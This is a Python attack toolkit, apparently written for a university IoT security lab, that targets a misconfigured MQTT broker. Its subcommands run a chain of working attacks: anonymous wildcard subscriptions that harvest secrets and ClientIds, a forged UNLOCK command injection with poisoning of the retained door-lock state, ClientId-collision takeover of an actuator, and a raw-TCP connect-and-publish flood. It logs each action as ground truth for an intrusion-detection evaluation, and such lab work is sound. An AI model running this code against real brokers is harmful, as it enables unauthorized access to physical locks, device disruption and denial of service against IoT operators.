#!/usr/bin/env python3
"""
mqtt_attack.py  --  attack toolkit for the mqtt-attack-detect lab.

A rogue IoT device on the IoT LAN that abuses *legitimate* MQTT features
against a misconfigured broker. Nothing here is an off-the-shelf tool: the
pub/sub abuse is driven with a normal client library and the flooding is built
from hand-crafted MQTT control packets over raw TCP sockets.

Subcommands
  recon                     A1  anonymous CONNECT; subscribe '#' and '$SYS/#';
                                enumerate topics / ClientIds / the secret code;
                                write loot + a discovered.env for later stages.
  inject                    A2  publish a forged UNLOCK to the command topic and
                                poison the retained lock state (uses discovered
                                site, nothing hard-coded).
  takeover                  A3  connect with the actuator's discovered ClientId
                                to knock it offline (ClientId collision).
  flood [seconds]           A4  hand-crafted CONNECT+PUBLISH flood over raw TCP.
  verify                        post-hardening check: is anonymous access now
                                refused? writes verify_hardened.txt.
  all                           run A1->A4 in sequence (reference attack path).

Every malicious action is timestamped into attack_truth.log, which the IDS
evaluation (analyze.py) uses as ground truth.

Student-written for CENG519 term project.
"""
import os
import sys
import time
import socket
import struct

try:
    import paho.mqtt.client as mqtt
    HAVE_PAHO = True
except ImportError:
    HAVE_PAHO = False

LAB = "/home/ubuntu/lab"
HOME = "/home/ubuntu"
BROKER = "172.30.0.10"
PORT = 1883

LOOT = "/var/labresult/recon_loot.txt"
DISCOVERED = os.path.join(LAB, "discovered.env")
TRUTH = os.path.join(HOME, "attack_truth.log")
VERIFY = "/var/labresult/verify_hardened.txt"


def read_conf(path):
    d = {}
    try:
        with open(path) as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#") and "=" in line:
                    k, v = line.split("=", 1)
                    d[k.strip()] = v.strip()
    except FileNotFoundError:
        pass
    return d


def my_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((BROKER, PORT))
        ip = s.getsockname()[0]
    except OSError:
        ip = "?"
    finally:
        s.close()
    return ip


SRC = my_ip()


def truth(event):
    ts = time.strftime("%Y-%m-%dT%H:%M:%S")
    with open(TRUTH, "a") as f:
        f.write("%s %.3f SRC=%s %s\n" % (ts, time.time(), SRC, event))


# --------------------------------------------------------------------------- #
#  A1 -- reconnaissance / eavesdropping (legitimate client, illegitimate scope)
# --------------------------------------------------------------------------- #
def recon(duration=12):
    if not HAVE_PAHO:
        print("paho-mqtt required for recon")
        return 1
    seen_topics = set()
    clientids = set()
    site = [None]
    secret = [None]

    def on_connect(c, u, flags, rc):
        truth("A1_RECON connect rc=%d" % rc)
        if rc != 0:
            print("recon: CONNECT refused rc=%d (broker may be hardened)" % rc)
            return
        # The two scope-abusing subscriptions a real operator never issues:
        c.subscribe("#", qos=0)
        c.subscribe("$SYS/#", qos=0)
        truth("A1_RECON subscribe '#' and '$SYS/#'")

    def on_message(c, u, msg):
        seen_topics.add(msg.topic)
        payload = msg.payload.decode(errors="replace")
        parts = msg.topic.split("/")
        if len(parts) >= 2 and parts[0] == "site":
            site[0] = parts[1]
        if "ACCESSCODE=" in payload:
            secret[0] = payload.strip()
            truth("A1_EAVESDROP captured secret on %s" % msg.topic)
        if "clientid=" in payload:
            for tok in payload.replace(";", " ").split():
                if tok.startswith("clientid="):
                    clientids.add(tok.split("=", 1)[1])

    c = mqtt.Client(client_id="probe-%d" % (os.getpid() % 1000),
                    clean_session=True)
    c.on_connect = on_connect
    c.on_message = on_message
    try:
        c.connect(BROKER, PORT, keepalive=20)
    except OSError as e:
        print("recon: cannot connect: %s" % e)
        return 1
    c.loop_start()
    time.sleep(duration)
    c.loop_stop()
    c.disconnect()

    actuator_cid = next((x for x in clientids if x.startswith("act-")), None)
    with open(LOOT, "w") as f:
        f.write("# A1 reconnaissance loot  (attacker %s)\n" % SRC)
        f.write("SITE=%s\n" % site[0])
        f.write("ACTUATOR_CID=%s\n" % actuator_cid)
        f.write("SECRET=%s\n" % secret[0])
        f.write("\n# topics observed (%d):\n" % len(seen_topics))
        for t in sorted(seen_topics):
            f.write("  %s\n" % t)
        f.write("\n# clientids observed:\n")
        for cid in sorted(clientids):
            f.write("  %s\n" % cid)
    with open(DISCOVERED, "w") as f:
        f.write("SITE=%s\n" % (site[0] or ""))
        f.write("ACTUATOR_CID=%s\n" % (actuator_cid or ""))
        if site[0]:
            f.write("CMD_TOPIC=site/%s/lock/cmd\n" % site[0])
            f.write("STATE_TOPIC=site/%s/lock/state\n" % site[0])
    print("recon done: SITE=%s actuator_cid=%s secret=%s topics=%d" %
          (site[0], actuator_cid, secret[0], len(seen_topics)))
    return 0


# --------------------------------------------------------------------------- #
#  A2 -- command injection + retained poisoning
# --------------------------------------------------------------------------- #
def inject():
    if not HAVE_PAHO:
        return 1
    disc = read_conf(DISCOVERED)
    cmd_topic = disc.get("CMD_TOPIC")
    state_topic = disc.get("STATE_TOPIC")
    if not cmd_topic:
        print("inject: run recon first (no discovered command topic)")
        return 1
    c = mqtt.Client(client_id="probe-inj", clean_session=True)
    try:
        c.connect(BROKER, PORT, keepalive=20)
    except OSError as e:
        print("inject: cannot connect: %s" % e)
        return 1
    c.loop_start()
    time.sleep(1)
    r = c.publish(cmd_topic, "UNLOCK injected", qos=1)
    r.wait_for_publish()
    truth("A2_INJECT publish UNLOCK to %s" % cmd_topic)
    # poison retained state so dashboards believe the door is unlocked
    c.publish(state_topic, '{"lock": "UNLOCKED", "poisoned": true}',
              qos=1, retain=True)
    truth("A2_POISON retained %s = UNLOCKED" % state_topic)
    time.sleep(1)
    c.loop_stop()
    c.disconnect()
    print("inject done -> %s" % cmd_topic)
    return 0


# --------------------------------------------------------------------------- #
#  A3 -- ClientId takeover
# --------------------------------------------------------------------------- #
def takeover(rounds=3):
    if not HAVE_PAHO:
        return 1
    disc = read_conf(DISCOVERED)
    cid = disc.get("ACTUATOR_CID")
    if not cid:
        print("takeover: run recon first (actuator ClientId unknown)")
        return 1
    truth("A3_TAKEOVER target clientid=%s" % cid)
    for i in range(rounds):
        c = mqtt.Client(client_id=cid, clean_session=False)
        try:
            c.connect(BROKER, PORT, keepalive=30)
        except OSError as e:
            print("takeover: connect failed: %s" % e)
            return 1
        c.loop_start()
        truth("A3_TAKEOVER round=%d connected as %s" % (i + 1, cid))
        time.sleep(2)   # hold the ClientId -> real actuator is kicked
        c.loop_stop()
        c.disconnect()
        time.sleep(1)
    print("takeover done: impersonated %s x%d" % (cid, rounds))
    return 0


# --------------------------------------------------------------------------- #
#  A4 -- flooding DoS with hand-crafted MQTT control packets (raw TCP)
# --------------------------------------------------------------------------- #
def _remaining_length(n):
    out = b""
    while True:
        b = n % 128
        n //= 128
        if n > 0:
            b |= 0x80
        out += bytes([b])
        if n == 0:
            break
    return out


def _connect_packet(client_id):
    payload = struct.pack("!H", 4) + b"MQTT" + bytes([4, 0x02]) + \
        struct.pack("!H", 20)                       # keepalive
    cid = client_id.encode()
    payload += struct.pack("!H", len(cid)) + cid
    return bytes([0x10]) + _remaining_length(len(payload)) + payload


def _publish_packet(topic, msg):
    t = topic.encode()
    m = msg.encode()
    body = struct.pack("!H", len(t)) + t + m        # QoS 0, no packet id
    return bytes([0x30]) + _remaining_length(len(body)) + body


def flood(seconds=None):
    conf = read_conf(os.path.join(LAB, "attack.conf"))
    rate = int(conf.get("FLOOD_RATE", "400"))
    seconds = int(seconds) if seconds else 10
    truth("A4_FLOOD start rate=%d/s duration=%ds" % (rate, seconds))
    disc = read_conf(DISCOVERED)
    site = disc.get("SITE", "site0")
    topic = "site/%s/flood/x" % site
    interval = 1.0 / rate if rate > 0 else 0.0
    sent = 0
    conns = 0
    end = time.time() + seconds
    pkt = _publish_packet(topic, "X" * 32)
    while time.time() < end:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            s.connect((BROKER, PORT))
            s.sendall(_connect_packet("f%d" % (conns % 10000)))
            conns += 1
            # burst of hand-crafted PUBLISH packets on this connection
            for _ in range(20):
                s.sendall(pkt)
                sent += 1
                if interval:
                    time.sleep(interval)
                if time.time() >= end:
                    break
            s.close()
        except OSError:
            # broker refusing/overloaded -- expected under hardening/limits
            time.sleep(0.05)
    truth("A4_FLOOD end connects=%d publishes=%d" % (conns, sent))
    print("flood done: %d connects, %d publishes at ~%d/s" % (conns, sent, rate))
    return 0


# --------------------------------------------------------------------------- #
#  post-hardening verification
# --------------------------------------------------------------------------- #
def verify():
    if not HAVE_PAHO:
        return 1
    refused = {"v": False}
    got_secret = {"v": False}

    def on_connect(c, u, flags, rc):
        if rc != 0:
            refused["v"] = True
        else:
            c.subscribe("#", qos=0)

    def on_message(c, u, msg):
        if "ACCESSCODE=" in msg.payload.decode(errors="replace"):
            got_secret["v"] = True

    c = mqtt.Client(client_id="probe-verify", clean_session=True)
    c.on_connect = on_connect
    c.on_message = on_message
    try:
        c.connect(BROKER, PORT, keepalive=20)
        c.loop_start()
        time.sleep(6)
        c.loop_stop()
        c.disconnect()
    except OSError:
        refused["v"] = True

    anon_blocked = refused["v"] or not got_secret["v"]
    with open(VERIFY, "w") as f:
        f.write("ANON_REFUSED=%s\n" % ("yes" if refused["v"] else "no"))
        f.write("SECRET_LEAKED=%s\n" % ("yes" if got_secret["v"] else "no"))
        if anon_blocked:
            f.write("HARDENING_OK anonymous eavesdropping is blocked\n")
        else:
            f.write("HARDENING_FAIL broker still leaks to anonymous clients\n")
    truth("VERIFY anon_refused=%s secret_leaked=%s" %
          (refused["v"], got_secret["v"]))
    print("verify: anon_refused=%s secret_leaked=%s" %
          (refused["v"], got_secret["v"]))
    return 0


def main():
    cmd = sys.argv[1] if len(sys.argv) > 1 else "recon"
    arg = sys.argv[2] if len(sys.argv) > 2 else None
    if cmd == "recon":
        return recon()
    if cmd == "inject":
        return inject()
    if cmd == "takeover":
        return takeover()
    if cmd == "flood":
        return flood(arg)
    if cmd == "verify":
        return verify()
    if cmd == "all":
        recon(); time.sleep(1)
        inject(); time.sleep(1)
        takeover(); time.sleep(1)
        flood(10)
        return 0
    print(__doc__)
    return 2


if __name__ == "__main__":
    sys.exit(main())
